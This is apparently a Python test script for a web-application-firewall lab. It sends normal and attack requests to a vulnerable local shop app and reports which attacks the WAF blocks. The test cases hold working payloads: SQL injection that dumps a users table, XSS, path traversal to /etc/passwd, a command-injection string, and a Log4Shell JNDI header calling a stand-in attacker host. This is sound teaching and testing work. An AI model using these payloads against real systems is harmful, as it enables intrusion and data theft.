"""Send normal and attack requests to the Tiny Shop, with and without the WAF.

Usage (from the waf-lab folder, after `docker compose up -d --build`):
    python3 attacks/run_attacks.py

It only talks to 127.0.0.1. Uses the Python standard library only.
Writes results/report.md and prints a summary table.
"""
import json
import re
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

DIRECT = "http://127.0.0.1:8081"
WAF = "http://127.0.0.1:8080"
WAF_TLS = "https://127.0.0.1:8443"
TOTAL_PRODUCTS = 5
LAB_DIR = Path(__file__).resolve().parent.parent


def rows_in(body):
    return body.count("class='row'")


# Each case: id, kind, label, path, params, extra headers, and a check that
# says whether the attack WORKED against the unprotected app.
CASES = [
    # --- Normal traffic: the WAF should let these through (no false positives).
    dict(id="N1", kind="normal", label="Normal search", path="/search",
         params={"q": "laptop"}, check=None),
    dict(id="N2", kind="normal", label="Normal search with a space", path="/search",
         params={"q": "usb cable"}, check=None),
    dict(id="N3", kind="normal", label="Name with an apostrophe", path="/search",
         params={"q": "O'Brien"}, check=None),
    dict(id="N4", kind="normal", label="Read the public note", path="/file",
         params={"name": "welcome.txt"}, check=None),
    # --- Attacks.
    dict(id="A1", kind="attack", label="SQL injection: return every row", path="/search",
         params={"q": "zzz' OR 1=1 --"},
         check=lambda b: rows_in(b) == TOTAL_PRODUCTS),
    dict(id="A2", kind="attack", label="SQL injection: steal the users table", path="/search",
         params={"q": "zzz' UNION SELECT username, password FROM users --"},
         check=lambda b: "FAKE-SECRET" in b),
    dict(id="A3", kind="attack", label="XSS: script tag", path="/search",
         params={"q": "<script>alert(1)</script>"},
         check=lambda b: "<script>alert(1)</script>" in b),
    dict(id="A4", kind="attack", label="XSS: image onerror", path="/search",
         params={"q": "<img src=x onerror=alert(1)>"},
         check=lambda b: "<img src=x onerror=alert(1)>" in b),
    dict(id="A5", kind="attack", label="Path traversal: read /etc/passwd", path="/file",
         params={"name": "../../../../etc/passwd"},
         check=lambda b: "root:" in b),
    dict(id="A6", kind="attack", label="Command injection attempt", path="/search",
         params={"q": "; cat /etc/passwd"},
         check=None),  # the app does not run shell commands; this tests the WAF only
    dict(id="A7", kind="attack", label="Scanner user agent (sqlmap)", path="/",
         params={}, headers={"User-Agent": "sqlmap/1.8"}, check=None),
    dict(id="A8", kind="attack", label="Log4Shell-style header", path="/",
         params={}, headers={"User-Agent": "${jndi:ldap://attacker.invalid/a}"}, check=None),
    dict(id="A9", kind="attack", label="Custom rule: ask for .env", path="/file",
         params={"name": ".env"}, check=None),
]


def send(base, case, run_id, tls_ctx=None):
    url = base + case["path"]
    if case["params"]:
        url += "?" + urllib.parse.urlencode(case["params"])
    # Send a name, not an IP, as Host: CRS rule 920350 flags numeric Host headers.
    headers = {"Host": "localhost", "User-Agent": "waf-lab-test/1.0", "Accept": "text/html"}
    headers.update(case.get("headers", {}))
    headers["X-Test-Id"] = f"{run_id}-{case['id']}"
    req = urllib.request.Request(url, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=10, context=tls_ctx) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as err:
        return err.code, err.read().decode("utf-8", "replace")
    except urllib.error.URLError as err:
        sys.exit(f"Cannot reach {base}: {err.reason}. Is `docker compose up -d` running?")


def direct_result(case, status, body):
    if status >= 500:
        return f"Error {status} (app broke)"
    if case["check"] is None:
        return f"{status} (not vulnerable / n.a.)" if case["kind"] == "attack" else f"{status} OK"
    return f"{status} EXPLOIT WORKED" if case["check"](body) else f"{status} no effect"


def waf_result(case, status):
    if status == 403:
        return "403 BLOCKED" if case["kind"] == "attack" else "403 BLOCKED (false positive!)"
    if case["kind"] == "attack":
        return f"{status} allowed (missed)"
    return f"{status} allowed"


def rule_hits(run_id):
    """Read the WAF's JSON audit log and map each test id to the rules that fired."""
    try:
        out = subprocess.run(["docker", "compose", "logs", "--no-color", "--no-log-prefix", "waf"],
                             cwd=LAB_DIR, capture_output=True, text=True, timeout=30).stdout
    except (OSError, subprocess.SubprocessError):
        return {}
    hits = {}
    for line in out.splitlines():
        start = line.find("{")
        if start < 0 or '"transaction"' not in line:
            continue
        try:
            tx = json.loads(line[start:])["transaction"]
        except (ValueError, KeyError):
            continue
        hdrs = {k.lower(): v for k, v in tx.get("request", {}).get("headers", {}).items()}
        test_id = hdrs.get("x-test-id", "")
        if not test_id.startswith(run_id):
            continue
        rules = []
        for msg in tx.get("messages", []):
            rid = msg.get("details", {}).get("ruleId", "")
            text = msg.get("message", "")
            # Skip the summary rules that only add up scores.
            if rid and not rid.startswith(("949", "980", "959")):
                rules.append(f"{rid} {text}")
        hits[test_id.split("-", 1)[1]] = rules
    return hits


def main():
    run_id = time.strftime("%H%M%S")
    tls_ctx = ssl.create_default_context()
    tls_ctx.check_hostname = False
    tls_ctx.verify_mode = ssl.CERT_NONE  # lab only: the WAF uses a self-signed certificate

    results = []
    for case in CASES:
        d_status, d_body = send(DIRECT, case, run_id)
        w_status, _ = send(WAF, case, run_id)
        results.append((case, direct_result(case, d_status, d_body), waf_result(case, w_status)))

    tls_status, _ = send(WAF_TLS, CASES[4], run_id + "tls", tls_ctx)
    time.sleep(1)
    hits = rule_hits(run_id)

    lines = [
        "# WAF lab results",
        "",
        f"Run at {time.strftime('%Y-%m-%d %H:%M:%S')}. Paranoia level and rules: see docker-compose.yml.",
        "",
        "| ID | Request | Without WAF (port 8081) | With WAF (port 8080) | Rules that fired |",
        "|---|---|---|---|---|",
    ]
    for case, d, w in results:
        rules = "<br>".join(hits.get(case["id"], [])) or "-"
        lines.append(f"| {case['id']} | {case['label']} | {d} | {w} | {rules} |")
    attacks = [r for r in results if r[0]["kind"] == "attack"]
    normals = [r for r in results if r[0]["kind"] == "normal"]
    blocked = sum("BLOCKED" in w for _, _, w in attacks)
    false_pos = sum("BLOCKED" in w for _, _, w in normals)
    worked = sum("EXPLOIT WORKED" in d for _, d, _ in attacks)
    lines += [
        "",
        f"- Attacks that worked on the unprotected app: **{worked}**",
        f"- Attacks blocked by the WAF: **{blocked} of {len(attacks)}**",
        f"- Normal requests wrongly blocked (false positives): **{false_pos} of {len(normals)}**",
        f"- Same SQL injection (A1) sent over HTTPS to port 8443: status **{tls_status}**",
        "",
        "Note: the WAF does not fix the app. N3 shows a normal name still breaks the",
        "unprotected app. The real fix is safe code (see README, exercise 3).",
    ]
    report = "\n".join(lines) + "\n"
    out = LAB_DIR / "results" / "report.md"
    out.parent.mkdir(exist_ok=True)
    out.write_text(report, encoding="utf-8")
    print(report)
    print(f"Saved to {out}")


if __name__ == "__main__":
    main()
